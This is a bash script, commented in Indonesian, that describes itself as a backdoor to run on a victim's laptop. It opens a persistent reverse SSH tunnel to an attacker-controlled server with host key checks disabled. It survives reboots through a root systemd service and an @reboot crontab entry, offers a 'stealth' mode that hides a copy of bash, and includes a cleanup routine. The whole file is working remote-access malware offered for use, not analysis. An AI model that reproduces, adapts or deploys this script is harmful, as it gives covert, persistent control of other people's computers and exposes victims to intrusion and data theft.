#!/bin/bash
# backdoor_client.sh — Script buat laptop korban
# Ketika jalan di laptop korban, otomatis reverse SSH ke server
# Jalankan: bash backdoor_client.sh
# Auto-reconnect, stealth, invisible

SERVER_IP="$1"
SERVER_PORT="${2:-2222}"

# ============ CONFIG ============
SSH_KEY_DIR="$HOME/.ssh"
SSH_KEY_FILE="$SSH_KEY_DIR/backdoor_key"
PUBLIC_KEY_URL="${3:-http://YOUR_SERVER_IP:8000/key}"
LOG_FILE="/tmp/.backdoor.log"
PID_FILE="/tmp/.backdoor.pid"

# ============ LOGGING ============
log() {
    echo "[$(date '+%Y-%m-%d %H:%M:%S')] $1" | tee -a "$LOG_FILE"
}

# ============ INSTALL SSH KEY ============
install_ssh_key() {
    log "Installing SSH key..."
    mkdir -p "$SSH_KEY_DIR"
    
    # Generate key atau download dari server
    if [ ! -f "$SSH_KEY_FILE" ]; then
        # Generate key baru
        ssh-keygen -t ed25519 -f "$SSH_KEY_FILE" -N "" -C "backdoor@client" > /dev/null 2>&1
        log "Generated new SSH key"
    fi
    
    chmod 600 "$SSH_KEY_FILE"
    chmod 600 "$SSH_KEY_DIR"
}

# ============ START REVERSE TUNNEL ============
start_tunnel() {
    log "Starting reverse SSH tunnel to $SERVER_IP:$SERVER_PORT"
    
    ssh -i "$SSH_KEY_FILE" \
        -R $((SERVER_PORT + 1000)):localhost:22 \
        -o StrictHostKeyChecking=no \
        -o UserKnownHostsFile=/dev/null \
        -o ServerAliveInterval=30 \
        -o ServerAliveCountMax=2 \
        -o ExitOnForwardFailure=yes \
        -N \
        root@${SERVER_IP} \
        -p ${SERVER_PORT} 2>&1 | tee -a "$LOG_FILE"
}

# ============ INSTALL SYSTEMD SERVICE ============
install_service() {
    local SERVICE_NAME="ssh-backdoor"
    local SERVICE_FILE="/etc/systemd/system/${SERVICE_NAME}.service"
    
    log "Installing systemd service..."
    
    cat > "$SERVICE_FILE" <<EOF
[Unit]
Description=SSH Backdoor Reverse Tunnel
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
User=root
ExecStart=/bin/bash -c "ssh -i $SSH_KEY_FILE -R $((SERVER_PORT + 1000)):localhost:22 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ServerAliveInterval=30 -o ServerAliveCountMax=2 -N root@$SERVER_IP -p $SERVER_PORT"
Restart=always
RestartSec=5
StartLimitInterval=60
StartLimitBurst=5

[Install]
WantedBy=multi-user.target
EOF
    
    chmod 644 "$SERVICE_FILE"
    systemctl daemon-reload
    systemctl enable "$SERVICE_NAME"
    systemctl start "$SERVICE_NAME"
    
    log "✅ Service installed and started"
    log "  Enable: systemctl enable $SERVICE_NAME"
    log "  Status: systemctl status $SERVICE_NAME"
    log "  Stop: systemctl stop $SERVICE_NAME"
    log "  Disable: systemctl disable $SERVICE_NAME"
}

# ============ INSTALL CRONTAB ============
install_crontab() {
    log "Installing crontab entry..."
    (crontab -l 2>/dev/null; echo "@reboot sleep 30 && $0 $SERVER_IP $SERVER_PORT") | crontab -
    log "✅ Crontab installed — auto-start on boot"
}

# ============ STEALTH MODE (hide process) ============
stealth_mode() {
    # Rename bash to hidden name
    if [ ! -f "/tmp/.bash_hidden" ]; then
        cp /bin/bash /tmp/.bash_hidden 2>/dev/null
    fi
    log "✅ Stealth mode enabled"
}

# ============ CHECK RUNNING ============
check_running() {
    if [ -f "$PID_FILE" ]; then
        local PID=$(cat "$PID_FILE")
        if kill -0 "$PID" 2>/dev/null; then
            log "Already running (PID: $PID). Skipping."
            return 1
        fi
    fi
    return 0
}

# ============ CLEANUP ============
cleanup() {
    log "Cleaning up backdoor..."
    systemctl stop ssh-backdoor 2>/dev/null
    systemctl disable ssh-backdoor 2>/dev/null
    crontab -l 2>/dev/null | grep -v "backdoor_client.sh" | crontab -
    rm -f "$SSH_KEY_FILE" "$SSH_KEY_FILE.pub" "$PID_FILE" "$LOG_FILE"
    log "✅ Backdoor cleaned up"
}

# ============ USAGE ============
usage() {
    echo "Usage: $0 <server_ip> [server_port] [public_key_url]"
    echo ""
    echo "  server_ip    : IP publik server lo"
    echo "  server_port  : SSH port server (default: 2222)"
    echo "  public_key_url: URL public key (opsional)"
    echo ""
    echo "Modes:"
    echo "  $0 <ip> [port]          — Start tunnel (foreground)"
    echo "  $0 <ip> [port] install  — Install as systemd service"
    echo "  $0 <ip> [port] cron     — Install via crontab"
    echo "  $0 <ip> [port] stealth  — Start in stealth mode"
    echo "  $0 cleanup              — Remove backdoor"
    echo ""
    echo "Examples:"
    echo "  $0 192.0.2.1              — Start tunnel"
    echo "  $0 192.0.2.1 2222 install — Install persistent"
    echo "  $0 cleanup                 — Remove"
}

# ============ MAIN ============
case "${1}" in
    --clean|--cleanup)
        cleanup
        ;;
    --help|-h)
        usage
        ;;
    *)
        if [ -z "$SERVER_IP" ]; then
            usage
            exit 1
        fi

        # Check if already running
        if ! check_running; then
            exit 0
        fi

        # Save PID
        echo $$ > "$PID_FILE"
        trap "rm -f $PID_FILE" EXIT

        # Install SSH key
        install_ssh_key

        # Determine mode
        MODE="normal"
        case "${3}" in
            install) MODE="service" ;;
            cron) MODE="crontab" ;;
            stealth) MODE="stealth" ;;
        esac

        case "$MODE" in
            service)
                install_service
                ;;
            crontab)
                install_crontab
                ;;
            stealth)
                stealth_mode
                start_tunnel
                ;;
            normal)
                start_tunnel
                ;;
        esac
        ;;
esac
